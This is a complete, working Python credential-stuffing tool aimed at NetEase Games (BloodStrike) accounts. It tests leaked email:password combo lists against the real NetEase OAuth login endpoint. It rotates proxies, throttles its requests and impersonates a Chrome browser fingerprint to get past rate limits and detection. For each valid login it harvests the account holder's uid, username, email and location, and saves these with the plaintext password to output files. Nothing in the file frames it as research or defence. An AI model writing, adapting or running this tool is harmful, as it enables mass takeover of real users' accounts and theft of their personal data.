#!/usr/bin/env python3
"""
BloodStrike / NetEase Games account checker
- Validator: oauth email login (MD5 hash_password)
- Info wire: ucenter/user/info after valid login
Termux: pip install curl_cffi
  python bloodstrike_check.py -c combo.txt -p proxies.txt -t 20
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path

try:
    from curl_cffi import requests as crq
except ImportError:
    print("pip install curl_cffi")
    sys.exit(1)

# ── endpoints ────────────────────────────────────────────────────────────────
LOGIN_URL = "https://account.neteasegames.com/oauth/v2/email/login"
INFO_URL = "https://account.neteasegames.com/ucenter/user/info"
REDIRECT_URI = "https://account.neteasegames.com/account/home?lang=en_US"

UA = (
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
)

HDRS = {
    "Host": "account.neteasegames.com",
    "Accept": "application/json, text/plain, */*",
    "User-Agent": UA,
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "https://account.neteasegames.com",
    "Referer": "https://account.neteasegames.com/account/login?client_id=official",
}

INVALID_TOKENS = (
    "incorrect", "invalid", "wrong", "not found", "doesn't exist",
    "does not exist", "suspended", "locked", "frozen", "banned",
    "not registered", "no such",
)
RATE_TOKENS = (
    "too many", "rate limit", "rate_limit", "try later",
    "try again later", "too frequent", "exceeded", "maximum",
)
CAPTCHA_TOKENS = ("captcha", "verification", "verify", "human", "robot")

R = "\033[0m"
D = "\033[2m"
G = "\033[92m"
Rd = "\033[91m"
Y = "\033[93m"
C = "\033[96m"
M = "\033[95m"
W = "\033[97m"


# ── proxy pool ───────────────────────────────────────────────────────────────
class ProxyPool:
    def __init__(self, path):
        self.urls = []
        self.idx = 0
        self.lock = threading.Lock()
        self.health = {}
        if path and Path(path).exists():
            for line in Path(path).read_text(encoding="utf-8", errors="ignore").splitlines():
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                if line.startswith(("http://", "https://", "socks4://", "socks5://")):
                    self.urls.append(line)
                    continue
                parts = line.split(":")
                if len(parts) == 2 and parts[1].isdigit():
                    self.urls.append(f"http://{parts[0]}:{parts[1]}")
                elif len(parts) == 4 and parts[1].isdigit():
                    u = urllib.parse.quote(parts[2], safe="")
                    pw = urllib.parse.quote(parts[3], safe="")
                    self.urls.append(f"http://{u}:{pw}@{parts[0]}:{parts[1]}")
                elif len(parts) == 4 and parts[3].isdigit():
                    # user:pass:host:port
                    u = urllib.parse.quote(parts[0], safe="")
                    pw = urllib.parse.quote(parts[1], safe="")
                    self.urls.append(f"http://{u}:{pw}@{parts[2]}:{parts[3]}")

    def get(self):
        if not self.urls:
            return None
        with self.lock:
            now = time.time()
            for _ in range(len(self.urls)):
                url = self.urls[self.idx % len(self.urls)]
                self.idx += 1
                h = self.health.get(url, {"fails": 0, "cd": 0})
                if h["cd"] < now:
                    return {"http": url, "https": url}
            url = self.urls[self.idx % len(self.urls)]
            self.idx += 1
            return {"http": url, "https": url}

    def bad(self, proxies):
        if not proxies:
            return
        url = proxies.get("http") or proxies.get("https")
        with self.lock:
            h = self.health.setdefault(url, {"fails": 0, "cd": 0})
            h["fails"] += 1
            if h["fails"] >= 3:
                h["cd"] = time.time() + 180
                h["fails"] = 0

    def __len__(self):
        return len(self.urls)


class RateGate:
    def __init__(self, rate):
        self.rate = max(rate, 0.1)
        self.tokens = self.rate
        self.last = time.time()
        self.lock = threading.Lock()

    def wait(self):
        while True:
            with self.lock:
                now = time.time()
                self.tokens = min(self.rate, self.tokens + (now - self.last) * self.rate)
                self.last = now
                if self.tokens >= 1:
                    self.tokens -= 1
                    return
                sleep = (1 - self.tokens) / self.rate
            time.sleep(min(sleep, 0.25))


def parse_line(line):
    line = line.strip().lstrip("\ufeff")
    if not line or ":" not in line:
        return None
    a, p = line.split(":", 1)
    a, p = a.strip(), p.strip()
    return (a, p) if a and p else None


def load_combo(path):
    out = []
    for line in open(path, "r", encoding="utf-8", errors="ignore"):
        parsed = parse_line(line)
        if parsed:
            out.append(parsed)
    return out


def classify(code, msg):
    m = (msg or "").lower()
    if any(t in m for t in RATE_TOKENS):
        return "rate"
    if any(t in m for t in CAPTCHA_TOKENS):
        return "captcha"
    if any(t in m for t in INVALID_TOKENS):
        return "invalid"
    if code in (1006, 2011, 2012, 2013, 2015, 400, 401, 402, 403):
        return "invalid"
    if code in (2028, 2029, 2030):
        return "rate"
    if code in (2031, 2032):
        return "captcha"
    if code in (4100, 5000, 5001, 5002):
        return "error"
    return "invalid"


def fetch_info(session, timeout=20):
    """Wire: after valid login, pull ucenter profile."""
    info = {}
    try:
        ir = session.get(INFO_URL + "?lang=en_US", headers=HDRS, timeout=timeout)
        if ir.status_code != 200:
            return info
        ij = ir.json()
        if ij.get("code") != 0:
            return info
        u = ij.get("user") or {}
        info = {
            "uid": u.get("user_id"),
            "username": u.get("account_name"),
            "email": u.get("user_email"),
            "location": u.get("location"),
        }
    except Exception:
        pass
    return info


def check_account(session, account, password, timeout=20):
    """Validator (login) + info wire on success."""
    pw_hash = hashlib.md5(password.encode("utf-8")).hexdigest()
    body = urllib.parse.urlencode(
        {
            "account": account,
            "hash_password": pw_hash,
            "agreement_ids": "",
            "client_id": "official",
            "response_type": "cookie",
            "redirect_uri": REDIRECT_URI,
            "state": "official_state",
        }
    )
    try:
        r = session.post(
            LOGIN_URL + "?lang=en_US",
            headers=HDRS,
            data=body,
            timeout=timeout,
            allow_redirects=False,
        )
    except Exception as e:
        return {"status": "network", "reason": type(e).__name__, "account": account, "password": password}

    if r.status_code == 429:
        return {"status": "rate", "reason": "http_429", "account": account, "password": password}
    if r.status_code in (502, 503, 504):
        return {"status": "network", "reason": f"http_{r.status_code}", "account": account, "password": password}
    if r.status_code != 200:
        return {"status": "error", "reason": f"http_{r.status_code}", "account": account, "password": password}

    try:
        data = r.json()
    except Exception:
        txt = (r.text or "")[:200].lower()
        return {
            "status": "captcha" if "<html" in txt else "error",
            "reason": "bad_json",
            "account": account,
            "password": password,
        }

    code = data.get("code", -999)
    msg = data.get("msg") or data.get("message") or data.get("error") or ""

    if code != 0:
        kind = classify(code, msg)
        return {
            "status": kind,
            "reason": msg or f"code_{code}",
            "code": code,
            "account": account,
            "password": password,
        }

    # ── valid → info wire ────────────────────────────────────────────────────
    info = fetch_info(session, timeout=timeout)
    return {
        "status": "valid",
        "account": account,
        "password": password,
        "uid": info.get("uid"),
        "username": info.get("username"),
        "email": info.get("email"),
        "location": info.get("location"),
        "info_ok": bool(info.get("uid") or info.get("username")),
    }


class Stats:
    def __init__(self, total):
        self.total = total
        self.done = 0
        self.valid = 0
        self.invalid = 0
        self.error = 0
        self.rate = 0
        self.captcha = 0
        self.network = 0
        self.t0 = time.time()
        self.lock = threading.Lock()
        self.print_lock = threading.Lock()
        self.stop_flag = False

    def run(self):
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        while not self.stop_flag:
            with self.lock:
                done, valid, inv = self.done, self.valid, self.invalid
                err, rate, cap, net = self.error, self.rate, self.captcha, self.network
            elapsed = max(time.time() - self.t0, 0.001)
            speed = done / elapsed
            pct = (done / self.total * 100) if self.total else 0
            bar_len = 22
            filled = int(pct / 100 * bar_len)
            bar = f"{C}{'█' * filled}{D}{'░' * (bar_len - filled)}{R}"
            with self.print_lock:
                sys.stdout.write(
                    f"\r {W}[{bar}] {pct:5.1f}%{R} | "
                    f"{G}V:{valid}{R} {Rd}I:{inv}{R} {Y}R:{rate}{R} "
                    f"{M}C:{cap}{R} {D}E:{err} N:{net} | {speed:.1f}/s{R} \033[K"
                )
                sys.stdout.flush()
            time.sleep(0.12)

    def add(self, res):
        with self.lock:
            self.done += 1
            st = res.get("status")
            if st == "valid":
                self.valid += 1
            elif st == "invalid":
                self.invalid += 1
            elif st == "rate":
                self.rate += 1
            elif st == "captcha":
                self.captcha += 1
            elif st == "network":
                self.network += 1
            else:
                self.error += 1

    def hit(self, res):
        with self.print_lock:
            sys.stdout.write("\r\033[K")
            st = res.get("status")
            acct = res.get("account", "")
            if st == "valid":
                uid = res.get("uid") or "?"
                user = res.get("username") or "?"
                loc = res.get("location") or "?"
                em = res.get("email") or "?"
                flag = "" if res.get("info_ok") else f" {Y}(login ok, info weak){R}"
                print(
                    f" {G}[+]{R} {W}{acct}{R}{flag}\n"
                    f"     {D}uid={uid} | user={user} | email={em} | loc={loc}{R}"
                )
            elif st == "invalid":
                print(f" {Rd}[-]{R} {D}{acct}{R}")
            elif st == "rate":
                print(f" {Y}[!]{R} {D}{acct} | rate{R}")
            elif st == "captcha":
                print(f" {M}[?]{R} {D}{acct} | captcha{R}")
            else:
                print(f" {D}[.] {acct} | {res.get('reason')}{R}")
            sys.stdout.flush()


class Results:
    def __init__(self, base):
        self.dir = Path(base)
        self.dir.mkdir(parents=True, exist_ok=True)
        self.f_valid = open(self.dir / "valid.txt", "w", encoding="utf-8")
        self.f_invalid = open(self.dir / "invalid.txt", "w", encoding="utf-8")
        self.f_error = open(self.dir / "errors.txt", "w", encoding="utf-8")
        self.f_rate = open(self.dir / "rate.txt", "w", encoding="utf-8")
        self.f_captcha = open(self.dir / "captcha.txt", "w", encoding="utf-8")
        self.f_json = open(self.dir / "details.json", "w", encoding="utf-8")
        self.first = True
        self.f_json.write("[\n")
        self.lock = threading.Lock()

    def write(self, res):
        with self.lock:
            st = res.get("status")
            acct = res.get("account", "")
            pw = res.get("password", "")
            base = f"{acct}:{pw}"
            if st == "valid":
                uid = res.get("uid") or "?"
                user = res.get("username") or "?"
                loc = res.get("location") or "?"
                em = res.get("email") or "?"
                line = f"{base} | uid={uid} | user={user} | email={em} | loc={loc}\n"
                self.f_valid.write(line)
                self.f_valid.flush()
            elif st == "invalid":
                self.f_invalid.write(base + "\n")
                self.f_invalid.flush()
            elif st == "rate":
                self.f_rate.write(base + "\n")
                self.f_rate.flush()
            elif st == "captcha":
                self.f_captcha.write(base + "\n")
                self.f_captcha.flush()
            else:
                self.f_error.write(f"{base} | {res.get('reason', '?')}\n")
                self.f_error.flush()
            try:
                if not self.first:
                    self.f_json.write(",\n")
                self.first = False
                self.f_json.write(json.dumps(res, ensure_ascii=False))
                self.f_json.flush()
            except Exception:
                pass

    def close(self):
        for f in (self.f_valid, self.f_invalid, self.f_error, self.f_rate, self.f_captcha):
            f.close()
        self.f_json.write("\n]\n")
        self.f_json.close()


def worker(acct_pw, proxies, gate, timeout):
    acct, pw = acct_pw
    attempt = 0
    backoff = 1.5
    res = {"status": "error", "account": acct, "password": pw, "reason": "retries_exhausted"}

    while attempt < 3:
        attempt += 1
        gate.wait()
        p = proxies.get() if len(proxies) else None
        s = crq.Session(impersonate="chrome120")
        if p:
            s.proxies = p
        try:
            res = check_account(s, acct, pw, timeout=timeout)
        except Exception:
            res = {"status": "error", "reason": "exception", "account": acct, "password": pw}
        finally:
            try:
                s.close()
            except Exception:
                pass

        st = res.get("status")
        if st in ("valid", "invalid", "captcha"):
            return res
        if p:
            proxies.bad(p)
        if attempt < 3:
            time.sleep(backoff + random.uniform(0, 1))
            backoff = min(backoff * 2, 10)
    return res


def run(accounts, threads, proxy_path, rate, out_dir, timeout):
    proxies = ProxyPool(proxy_path) if proxy_path else ProxyPool(None)
    gate = RateGate(rate)
    stats = Stats(len(accounts))
    res_mgr = Results(out_dir)
    stats.run()
    print()
    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futs = [ex.submit(worker, ap, proxies, gate, timeout) for ap in accounts]
            for fut in as_completed(futs):
                try:
                    r = fut.result()
                except Exception:
                    r = {"status": "error", "account": "?", "reason": "future"}
                res_mgr.write(r)
                stats.add(r)
                stats.hit(r)
    except KeyboardInterrupt:
        print(f"\n {Y}stopped{R}")
    finally:
        stats.stop_flag = True
        time.sleep(0.15)
        res_mgr.close()
        print(f"\n\n {G}done.{R}")
        print(f" {D}out: {out_dir}{R}")
        print(
            f" {G}valid={stats.valid}{R} {Rd}invalid={stats.invalid}{R} "
            f"{Y}rate={stats.rate}{R} {M}captcha={stats.captcha}{R} "
            f"err={stats.error} net={stats.network}"
        )


BANNER = f"""
{M}  bloodstrike / netease checker{R}
{D}  validator = oauth login · info = ucenter/user/info{R}
"""


def main():
    ap = argparse.ArgumentParser(description="BloodStrike NetEase checker (login + info)")
    ap.add_argument("-c", "--combo", required=False, help="combo file email:pass")
    ap.add_argument("-p", "--proxy", help="proxy file")
    ap.add_argument("-t", "--threads", type=int, default=15)
    ap.add_argument("-r", "--rate", type=float, default=3.0, help="max requests per second")
    ap.add_argument("--timeout", type=int, default=20)
    args = ap.parse_args()

    print(BANNER)

    combo = args.combo
    if not combo:
        # auto pick Combo/*.txt
        c_dir = Path("Combo")
        if c_dir.exists():
            txts = list(c_dir.glob("*.txt"))
            if txts:
                combo = str(txts[0])
    if not combo or not Path(combo).exists():
        print(f" {Rd}[x]{R} need combo:  python bloodstrike_check.py -c combo.txt")
        return

    accounts = load_combo(combo)
    if not accounts:
        print(f" {Rd}[x]{R} no accounts in {combo}")
        return

    print(f" {C}[*]{R} loaded {W}{len(accounts)}{R} from {combo}")
    if args.proxy:
        print(f" {C}[*]{R} proxies {args.proxy}")
    print(f" {C}[*]{R} threads {args.threads} | rate {args.rate}/s | timeout {args.timeout}s\n")

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = Path("out") / f"bs_{Path(combo).stem}_{ts}"
    run(accounts, args.threads, args.proxy, args.rate, out_dir, args.timeout)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
